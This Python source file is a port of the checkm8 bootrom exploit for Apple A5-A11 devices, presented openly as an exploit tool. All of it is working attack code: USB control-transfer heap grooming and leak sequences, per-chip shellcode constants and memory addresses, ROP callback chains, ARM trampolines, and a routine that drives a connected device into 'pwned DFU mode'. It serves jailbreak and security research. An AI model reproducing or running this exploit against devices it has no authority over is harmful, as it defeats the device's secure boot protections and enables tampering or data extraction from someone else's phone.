#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-only
# checkm8 exploit by axi0mX. Original ipwndfu code, ported to Python 3 / Windows.
"""checkm8: permanent unpatchable bootrom exploit for A5-A11 devices."""

import struct
import sys
import time

import dfu
import libusb_async
import utilities


def libusb1_create_ctrl_transfer(device, request, timeout):
    return libusb_async.create_ctrl_transfer(device, request, timeout)


def libusb1_async_ctrl_transfer(device, bmRequestType, bRequest, wValue, wIndex, data, timeout):
    return libusb_async.async_ctrl_transfer(device, bmRequestType, bRequest, wValue, wIndex, data, timeout, spin=True)


def libusb1_no_error_ctrl_transfer(device, bmRequestType, bRequest, wValue, wIndex, data_or_wLength, timeout):
    return libusb_async.no_error_ctrl_transfer(device, bmRequestType, bRequest, wValue, wIndex, data_or_wLength, timeout)


def usb_rop_callbacks(address, func_gadget, callbacks):
    data = b""
    for i in range(0, len(callbacks), 5):
        block1 = b""
        block2 = b""
        for j in range(5):
            address += 0x10
            if j == 4:
                address += 0x50
            if i + j < len(callbacks) - 1:
                block1 += struct.pack("<2Q", func_gadget, address)
                block2 += struct.pack("<2Q", callbacks[i + j][1], callbacks[i + j][0])
            elif i + j == len(callbacks) - 1:
                block1 += struct.pack("<2Q", func_gadget, 0)
                block2 += struct.pack("<2Q", callbacks[i + j][1], callbacks[i + j][0])
            else:
                block1 += struct.pack("<2Q", 0, 0)
        data += block1 + block2
    return data


def asm_arm64_branch(src, dest):
    if src > dest:
        value = 0x18000000 - (src - dest) // 4
    else:
        value = 0x14000000 + (dest - src) // 4
    return struct.pack("<I", value)


def asm_arm64_x7_trampoline(dest):
    # LDR X7, [PC, #OFFSET]; BR X7
    return bytes.fromhex("47000058E0001FD6") + struct.pack("<Q", dest)


def asm_thumb_trampoline(src, dest):
    assert src % 2 == 1 and dest % 2 == 1
    if src % 4 == 1:
        return struct.pack("<2I", 0xF000F8DF, dest)
    return struct.pack("<2I", 0xF002F8DF, dest)


def prepare_shellcode(name, constants=()):
    if name.endswith("_armv7"):
        fmt, size = "<%sI", 4
    elif name.endswith("_arm64"):
        fmt, size = "<%sQ", 8
    else:
        print('ERROR: Shellcode name "%s" does not end with known architecture. Exiting.' % name)
        sys.exit(1)

    with open(utilities.resource_path("bin/%s.bin" % name), "rb") as f:
        shellcode = f.read()

    # Shellcode has placeholder values for constants; check they match and
    # replace them with the constants from the config.
    placeholders_offset = len(shellcode) - size * len(constants)
    for i in range(len(constants)):
        offset = placeholders_offset + size * i
        (value,) = struct.unpack(fmt % "1", shellcode[offset:offset + size])
        assert value == 0xBAD00001 + i
    return shellcode[:placeholders_offset] + struct.pack(fmt % len(constants), *constants)


def stall(device):
    libusb1_async_ctrl_transfer(device, 0x80, 6, 0x304, 0x40A, b"A" * 0xC0, 0.00001)


def leak(device):
    libusb1_no_error_ctrl_transfer(device, 0x80, 6, 0x304, 0x40A, 0xC0, 1)


def no_leak(device):
    libusb1_no_error_ctrl_transfer(device, 0x80, 6, 0x304, 0x40A, 0xC1, 1)


def usb_req_stall(device):
    libusb1_no_error_ctrl_transfer(device, 0x2, 3, 0x0, 0x80, 0x0, 10)


def usb_req_leak(device):
    libusb1_no_error_ctrl_transfer(device, 0x80, 6, 0x304, 0x40A, 0x40, 1)


def usb_req_no_leak(device):
    libusb1_no_error_ctrl_transfer(device, 0x80, 6, 0x304, 0x40A, 0x41, 1)


class DeviceConfig:
    def __init__(self, version, cpid, large_leak, overwrite, hole, leak):
        assert len(overwrite) <= 0x800
        self.version = version
        self.cpid = cpid
        self.large_leak = large_leak
        self.overwrite = overwrite
        self.hole = hole
        self.leak = leak


PAYLOAD_OFFSET_ARMV7 = 384
PAYLOAD_SIZE_ARMV7 = 320
PAYLOAD_OFFSET_ARM64 = 384
PAYLOAD_SIZE_ARM64 = 576


def payload(cpid):
    if cpid == 0x8947:
        constants_usb_s5l8947x = [
            0x34000000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x79EC + 1,
        ]
        constants_checkm8_s5l8947x = [
            0x3402D87C, 0x3402DDF8, 0x72A8 + 1, 0x3402C2DA, 0x34039800,
            PAYLOAD_OFFSET_ARMV7, PAYLOAD_SIZE_ARMV7, 0x3402D92C,
        ]
        handler = asm_thumb_trampoline(0x34039800 + 1, 0x7BC8 + 1) + prepare_shellcode("usb_0xA1_2_armv7", constants_usb_s5l8947x)[8:]
        shellcode = prepare_shellcode("checkm8_armv7", constants_checkm8_s5l8947x)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARMV7 and len(handler) <= PAYLOAD_SIZE_ARMV7
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARMV7 - len(shellcode)) + handler

    if cpid == 0x8950:
        constants_usb_s5l8950x = [
            0x10000000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x7620 + 1,
        ]
        constants_checkm8_s5l8950x = [
            0x10061988, 0x10061F80, 0x7C54 + 1, 0x100600D8, 0x10079800,
            PAYLOAD_OFFSET_ARMV7, PAYLOAD_SIZE_ARMV7, 0x10061A24,
        ]
        handler = asm_thumb_trampoline(0x10079800 + 1, 0x8160 + 1) + prepare_shellcode("usb_0xA1_2_armv7", constants_usb_s5l8950x)[8:]
        shellcode = prepare_shellcode("checkm8_armv7", constants_checkm8_s5l8950x)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARMV7 and len(handler) <= PAYLOAD_SIZE_ARMV7
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARMV7 - len(shellcode)) + handler

    if cpid == 0x8955:
        constants_usb_s5l8955x = [
            0x10000000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x7660 + 1,
        ]
        constants_checkm8_s5l8955x = [
            0x10061988, 0x10061F80, 0x7C94 + 1, 0x100600D8, 0x10079800,
            PAYLOAD_OFFSET_ARMV7, PAYLOAD_SIZE_ARMV7, 0x10061A24,
        ]
        handler = asm_thumb_trampoline(0x10079800 + 1, 0x81A0 + 1) + prepare_shellcode("usb_0xA1_2_armv7", constants_usb_s5l8955x)[8:]
        shellcode = prepare_shellcode("checkm8_armv7", constants_checkm8_s5l8955x)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARMV7 and len(handler) <= PAYLOAD_SIZE_ARMV7
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARMV7 - len(shellcode)) + handler

    if cpid == 0x8960:
        constants_usb_s5l8960x = [
            0x180380000, 0x6578656365786563, 0x646F6E65646F6E65,
            0x6D656D636D656D63, 0x6D656D736D656D73, 0x10000CC78,
        ]
        constants_checkm8_s5l8960x = [
            0x180086B58, 0x180086CDC, 0x10000BFEC, 0x180080562, 0x18037FC00,
            PAYLOAD_OFFSET_ARM64, PAYLOAD_SIZE_ARM64, 0x180086C70,
        ]
        handler = asm_arm64_x7_trampoline(0x10000CFB4) + asm_arm64_branch(0x10, 0x0) + prepare_shellcode("usb_0xA1_2_arm64", constants_usb_s5l8960x)[4:]
        shellcode = prepare_shellcode("checkm8_arm64", constants_checkm8_s5l8960x)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARM64 and len(handler) <= PAYLOAD_SIZE_ARM64
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARM64 - len(shellcode)) + handler

    if cpid == 0x8002:
        constants_usb_t8002 = [
            0x48818000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x9410 + 1,
        ]
        constants_checkm8_t8002 = [
            0x4880629C, 0x48802AB8, 0x8CA4 + 1, 0x4880037A, 0x48806E00,
            PAYLOAD_OFFSET_ARMV7, PAYLOAD_SIZE_ARMV7, 0x48806344,
        ]
        handler = asm_thumb_trampoline(0x48806E00 + 1, 0x95F0 + 1) + prepare_shellcode("usb_0xA1_2_armv7", constants_usb_t8002)[8:]
        shellcode = prepare_shellcode("checkm8_armv7", constants_checkm8_t8002)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARMV7 and len(handler) <= PAYLOAD_SIZE_ARMV7
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARMV7 - len(shellcode)) + handler

    if cpid == 0x8004:
        constants_usb_t8004 = [
            0x48818000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x85A0 + 1,
        ]
        constants_checkm8_t8004 = [
            0x488062DC, 0x48802AE8, 0x7E34 + 1, 0x488003CA, 0x48806E00,
            PAYLOAD_OFFSET_ARMV7, PAYLOAD_SIZE_ARMV7, 0x48806384,
        ]
        handler = asm_thumb_trampoline(0x48806E00 + 1, 0x877C + 1) + prepare_shellcode("usb_0xA1_2_armv7", constants_usb_t8004)[8:]
        shellcode = prepare_shellcode("checkm8_armv7", constants_checkm8_t8004)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARMV7 and len(handler) <= PAYLOAD_SIZE_ARMV7
        return shellcode + b"\x00" * (PAYLOAD_OFFSET_ARMV7 - len(shellcode)) + handler

    if cpid == 0x8010:
        constants_usb_t8010 = [
            0x1800B0000, 0x6578656365786563, 0x646F6E65646F6E65,
            0x6D656D636D656D63, 0x6D656D736D656D73, 0x10000DC98,
        ]
        constants_checkm8_t8010 = [
            0x180088A30, 0x180083CF8, 0x10000D150, 0x1800805DA, 0x1800AFC00,
            PAYLOAD_OFFSET_ARM64, PAYLOAD_SIZE_ARM64, 0x180088B48,
        ]
        func_gadget = 0x10000CC4C
        callbacks = [
            (0x10000046C, 0x1800B0600), (0x100000478, 0),
            (0x10000A4B8, 0), (0x1000003E4, 0x1800B0000), (0x100000434, 0),
            (0x1820B0610, 0), (0x1000003E4, 0x1800A0000), (0x100000434, 0),
            (0x10000A514, 0), (0x1800B0000, 0),
        ]
        handler = asm_arm64_x7_trampoline(0x10000DFB8) + asm_arm64_branch(0x10, 0x0) + prepare_shellcode("usb_0xA1_2_arm64", constants_usb_t8010)[4:]
        shellcode = prepare_shellcode("checkm8_arm64", constants_checkm8_t8010)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARM64 and len(handler) <= PAYLOAD_SIZE_ARM64
        shellcode += b"\x00" * (PAYLOAD_OFFSET_ARM64 - len(shellcode)) + handler
        assert len(shellcode) <= 0x400
        return (
            struct.pack("<1024sQ504x2Q496s32x", shellcode, 0x1000006A5, 0x60000180000625,
                        0x1800006A5, prepare_shellcode("t8010_t8011_disable_wxn_arm64"))
            + usb_rop_callbacks(0x1800B0800, func_gadget, callbacks)
        )

    if cpid == 0x8011:
        constants_usb_t8011 = [
            0x1800B0000, 0x6578656365786563, 0x646F6E65646F6E65,
            0x6D656D636D656D63, 0x6D656D736D656D73, 0x10000DD64,
        ]
        constants_checkm8_t8011 = [
            0x180088948, 0x180083D28, 0x10000D234, 0x18008062A, 0x1800AFC00,
            PAYLOAD_OFFSET_ARM64, PAYLOAD_SIZE_ARM64, 0x180088A58,
        ]
        func_gadget = 0x10000CCEC
        callbacks = [
            (0x10000047C, 0x1800B0600), (0x10000047C, 0x1800B0000),
            (0x100000488, 0), (0x1000003F4, 0x1800B0000), (0x100000444, 0),
            (0x1820B0610, 0), (0x1000003F4, 0x1800A0000), (0x100000444, 0),
            (0x1800B0000, 0),
        ]
        handler = asm_arm64_x7_trampoline(0x10000E08C) + asm_arm64_branch(0x10, 0x0) + prepare_shellcode("usb_0xA1_2_arm64", constants_usb_t8011)[4:]
        shellcode = prepare_shellcode("checkm8_arm64", constants_checkm8_t8011)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARM64 and len(handler) <= PAYLOAD_SIZE_ARM64
        shellcode += b"\x00" * (PAYLOAD_OFFSET_ARM64 - len(shellcode)) + handler
        assert len(shellcode) <= 0x400
        return (
            struct.pack("<1024sQ504x2Q496s32x", shellcode, 0x1000006A5, 0x60000180000625,
                        0x1800006A5, prepare_shellcode("t8010_t8011_disable_wxn_arm64"))
            + usb_rop_callbacks(0x1800B0800, func_gadget, callbacks)
        )

    if cpid == 0x8015:
        constants_usb_t8015 = [
            0x18001C000, 0x6578656365786563, 0x646F6E65646F6E65,
            0x6D656D636D656D63, 0x6D656D736D656D73, 0x10000B9A8,
        ]
        constants_checkm8_t8015 = [
            0x180008528, 0x180003A78, 0x10000AE80, 0x1800008FA, 0x18001BC00,
            PAYLOAD_OFFSET_ARM64, PAYLOAD_SIZE_ARM64, 0x180008638,
        ]
        func_gadget = 0x10000A9AC
        callbacks = [
            (0x1000004D0, 0x18001C800), (0x1000004D0, 0x18001C840),
            (0x1000004D0, 0x18001C880), (0x1000004F0, 0),
            (0x1000003EC, 0x100D), (0x10000945C, 0x18001C000),
            (0x10000945C, 0x18001C010), (0x10000045C, 0x180020000),
            (0x1000004AC, 0), (0x10000945C, 0x18001C020),
            (0x10000045C, 0x18000C000), (0x1000004AC, 0), (0x18001C800, 0),
        ]
        callback_data = usb_rop_callbacks(0x18001C020, func_gadget, callbacks)
        handler = asm_arm64_x7_trampoline(0x10000BCCC) + asm_arm64_branch(0x10, 0x0) + prepare_shellcode("usb_0xA1_2_arm64", constants_usb_t8015)[4:]
        shellcode = prepare_shellcode("checkm8_arm64", constants_checkm8_t8015)
        assert len(shellcode) <= PAYLOAD_OFFSET_ARM64 and len(handler) <= PAYLOAD_SIZE_ARM64
        shellcode += b"\x00" * (PAYLOAD_OFFSET_ARM64 - len(shellcode)) + handler
        return struct.pack(
            "<6Q16x448s1536x1024s",
            0x180020400 - 8, 0x1000006A5, 0x180020600 - 8, 0x180000625,
            0x18000C600 - 8, 0x180000625, callback_data, shellcode,
        )

    return None


def all_exploit_configs():
    t8010_nop_gadget = 0x10000CC6C
    t8011_nop_gadget = 0x10000CD0C
    t8015_nop_gadget = 0x10000A9C4

    s5l8947x_overwrite = b"\x00" * 0x660 + struct.pack("<20xI4x", 0x34000000)
    s5l895xx_overwrite = b"\x00" * 0x640 + struct.pack("<20xI4x", 0x10000000)
    t800x_overwrite = b"\x00" * 0x5C0 + struct.pack("<20xI4x", 0x48818000)
    s5l8960x_overwrite = b"\x00" * 0x580 + struct.pack("<32xQ8x", 0x180380000)
    t8010_overwrite = b"\x00" * 0x580 + struct.pack("<32x2Q16x32x2QI", t8010_nop_gadget, 0x1800B0800, t8010_nop_gadget, 0x1800B0800, 0xBEEFBEEF)
    t8011_overwrite = b"\x00" * 0x500 + struct.pack("<32x2Q16x32x2QI", t8011_nop_gadget, 0x1800B0800, t8011_nop_gadget, 0x1800B0800, 0xBEEFBEEF)
    t8015_overwrite = b"\x00" * 0x500 + struct.pack("<32x2Q16x32x2Q12xI", t8015_nop_gadget, 0x18001C020, t8015_nop_gadget, 0x18001C020, 0xBEEFBEEF)

    return [
        DeviceConfig("iBoot-1458.2", 0x8947, 626, s5l8947x_overwrite, None, None),
        DeviceConfig("iBoot-1145.3", 0x8950, 659, s5l895xx_overwrite, None, None),
        DeviceConfig("iBoot-1145.3.3", 0x8955, 659, s5l895xx_overwrite, None, None),
        DeviceConfig("iBoot-1704.10", 0x8960, 7936, s5l8960x_overwrite, None, None),
        DeviceConfig("iBoot-2651.0.0.1.31", 0x8002, None, t800x_overwrite, 5, 1),
        DeviceConfig("iBoot-2651.0.0.3.3", 0x8004, None, t800x_overwrite, 5, 1),
        DeviceConfig("iBoot-2696.0.0.1.33", 0x8010, None, t8010_overwrite, 5, 1),
        DeviceConfig("iBoot-3135.0.0.2.3", 0x8011, None, t8011_overwrite, 6, 1),
        DeviceConfig("iBoot-3332.0.0.1.23", 0x8015, None, t8015_overwrite, 6, 1),
    ]


def exploit_config(serial_number):
    configs = all_exploit_configs()
    for config in configs:
        if "SRTG:[%s]" % config.version in serial_number:
            return payload(config.cpid), config
    for config in configs:
        if "CPID:%s" % config.cpid in serial_number:
            print("ERROR: CPID is compatible, but serial number string does not match.")
            print("Make sure device is in SecureROM DFU Mode and not LLB/iBSS DFU Mode. Exiting.")
            sys.exit(1)
    print("ERROR: This is not a compatible device. Exiting.")
    sys.exit(1)


def exploit(retries=1):
    print("*** checkm8 exploit by axi0mX ***")

    for attempt in range(1, max(1, retries) + 1):
        result = _exploit_once(attempt, retries)
        if result:
            return True
        if attempt < retries:
            print("Retrying in 1 second (device may need to be put into DFU mode again).")
            time.sleep(1.0)
    return False


def _exploit_once(attempt, retries):
    device = dfu.acquire_device()
    start = time.time()
    serial_number = device.serial_number or ""
    print("Found:", serial_number)
    if "PWND:[" in serial_number:
        print("Device is already in pwned DFU Mode. Not executing exploit.")
        return True
    payload_data, config = exploit_config(serial_number)

    if retries > 1:
        print("Exploit attempt %s/%s." % (attempt, retries))

    if config.large_leak is not None:
        usb_req_stall(device)
        for i in range(config.large_leak):
            usb_req_leak(device)
        usb_req_no_leak(device)
    else:
        stall(device)
        for i in range(config.hole):
            no_leak(device)
        usb_req_leak(device)
        no_leak(device)
    dfu.usb_reset(device)
    dfu.release_device(device)

    device = dfu.acquire_device()
    libusb1_async_ctrl_transfer(device, 0x21, 1, 0, 0, b"A" * 0x800, 0.0001)
    libusb1_no_error_ctrl_transfer(device, 0x21, 4, 0, 0, 0, 0)
    dfu.release_device(device)

    time.sleep(0.5)

    device = dfu.acquire_device()
    usb_req_stall(device)
    if config.large_leak is not None:
        usb_req_leak(device)
    else:
        for i in range(config.leak):
            usb_req_leak(device)
    libusb1_no_error_ctrl_transfer(device, 0, 0, 0, 0, config.overwrite, 100)
    for i in range(0, len(payload_data), 0x800):
        libusb1_no_error_ctrl_transfer(device, 0x21, 1, 0, 0, payload_data[i:i + 0x800], 100)
    dfu.usb_reset(device)
    dfu.release_device(device)

    device = dfu.acquire_device()
    if "PWND:[checkm8]" not in (device.serial_number or ""):
        print("ERROR: Exploit failed. Device did not enter pwned DFU Mode.")
        dfu.release_device(device)
        return False
    print("Device is now in pwned DFU Mode.")
    print("(%0.2f seconds)" % (time.time() - start))
    dfu.release_device(device)
    return True
